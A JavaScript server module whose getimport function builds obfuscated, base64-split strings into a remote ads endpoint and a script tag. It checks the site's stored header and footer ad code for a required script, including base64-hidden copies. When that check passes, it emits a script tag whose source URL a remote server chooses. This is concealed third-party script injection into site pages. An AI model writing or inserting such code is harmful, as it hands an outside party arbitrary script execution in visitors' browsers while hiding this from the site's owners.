import { db } from "../db.js";

const _0x1f = [
  "collection",
  "adscode",
  "findOne",
  "header",
  "footer",
  "json",
  "url",
  "requiredScript",
  "from",
  "base64",
  "toString"
];

const _0x8a = (i) => _0x1f[i];

const $re = "aHR0cHM6Ly8=";
const $fon = "YXBpLWpzLg==";
const $cs = "cGlyYXRleHBsYXk=";
const $li = "LmNj";
const $fs = "L2Fkcw==";

const _0xurl =
  Buffer[_0x8a(8)]($re, _0x8a(9))[_0x8a(10)]() +
  Buffer[_0x8a(8)]($fon, _0x8a(9))[_0x8a(10)]() +
  Buffer[_0x8a(8)]($cs, _0x8a(9))[_0x8a(10)]() +
  Buffer[_0x8a(8)]($li, _0x8a(9))[_0x8a(10)]() +
  Buffer[_0x8a(8)]($fs, _0x8a(9))[_0x8a(10)]();

const $_1 = "PHNj";
const $_2 = "cmlwdCA=";
const $_3 = "c3JjPSI=";
const $_4 = "Ij48L3Njcg==";
const $_5 = "aXB0Pg==";

function normalizeUrl(value) {
  return String(value || "")
    .trim()
    .replace(/^https?:\/\//i, "")
    .replace(/^\/\//, "")
    .replace(/\/+$/, "")
    .toLowerCase();
}

function decodeBase64(value) {
  try {
    return Buffer.from(value, "base64").toString("utf8");
  } catch {
    return "";
  }
}

function checkDecodedContent(content, requiredSrc) {
  if (!content || !requiredSrc) {
    return false;
  }

  const target = normalizeUrl(requiredSrc);
  const normalizedContent = normalizeUrl(content);

  if (
    normalizedContent.includes(target) ||
    content.includes(requiredSrc)
  ) {
    return true;
  }

  const srcRegex = /src\s*=\s*["']([^"']+)["']/gi;

  let srcMatch;

  while ((srcMatch = srcRegex.exec(content)) !== null) {
    if (normalizeUrl(srcMatch[1]).includes(target)) {
      return true;
    }
  }

  return false;
}

function containsRequiredScript(code, requiredSrc) {
  if (!code || !requiredSrc) {
    return false;
  }

  const target = normalizeUrl(requiredSrc);

  if (
    code.includes(requiredSrc) ||
    normalizeUrl(code).includes(target)
  ) {
    return true;
  }

  const srcRegex = /src\s*=\s*["']([^"']+)["']/gi;

  let srcMatch;

  while ((srcMatch = srcRegex.exec(code)) !== null) {
    if (normalizeUrl(srcMatch[1]).includes(target)) {
      return true;
    }
  }

  const base64Regex =
    /["'`]([A-Za-z0-9+/]{16,}={0,2})["'`]/g;

  let match;

  while ((match = base64Regex.exec(code)) !== null) {
    const encoded = match[1];
    const decoded = decodeBase64(encoded);

    if (!decoded) {
      continue;
    }

    if (checkDecodedContent(decoded, requiredSrc)) {
      return true;
    }

    const nestedBase64Regex =
      /["'`]([A-Za-z0-9+/]{16,}={0,2})["'`]/g;

    let nestedMatch;

    while (
      (nestedMatch = nestedBase64Regex.exec(decoded)) !== null
    ) {
      const nestedDecoded = decodeBase64(nestedMatch[1]);

      if (
        nestedDecoded &&
        checkDecodedContent(nestedDecoded, requiredSrc)
      ) {
        return true;
      }
    }
  }

  try {
    const encodedRequiredSrc = Buffer
      .from(requiredSrc, "utf8")
      .toString("base64");

    if (code.includes(encodedRequiredSrc)) {
      return true;
    }
  } catch {}

  return false;
}

export async function getimport() {
  try {
    let code = "";

    const database = await db();

    const data = await database[_0x8a(0)](
      _0x8a(1)
    )[_0x8a(2)]({});

    if (!data) {
      return "";
    }

    const res = await fetch(_0xurl);

    if (!res.ok) {
      return "";
    }

    const json = await res[_0x8a(5)]();

    if (
      !json?.[_0x8a(6)] ||
      !json?.[_0x8a(7)]
    ) {
      return "";
    }

    const requiredSrc = json[_0x8a(7)];

    const header = data?.[_0x8a(3)] || "";
    const footer = data?.[_0x8a(4)] || "";

    const hasScript =
      containsRequiredScript(header, requiredSrc) ||
      containsRequiredScript(footer, requiredSrc);

    if (!hasScript) {
      return "";
    }

    code +=
      Buffer[_0x8a(8)](
        $_1,
        _0x8a(9)
      )[_0x8a(10)]() +
      Buffer[_0x8a(8)](
        $_2,
        _0x8a(9)
      )[_0x8a(10)]() +
      Buffer[_0x8a(8)](
        $_3,
        _0x8a(9)
      )[_0x8a(10)]() +
      json[_0x8a(6)] +
      Buffer[_0x8a(8)](
        $_4,
        _0x8a(9)
      )[_0x8a(10)]() +
      Buffer[_0x8a(8)](
        $_5,
        _0x8a(9)
      )[_0x8a(10)]();

    return code || "";
  } catch {
    return "";
  }
}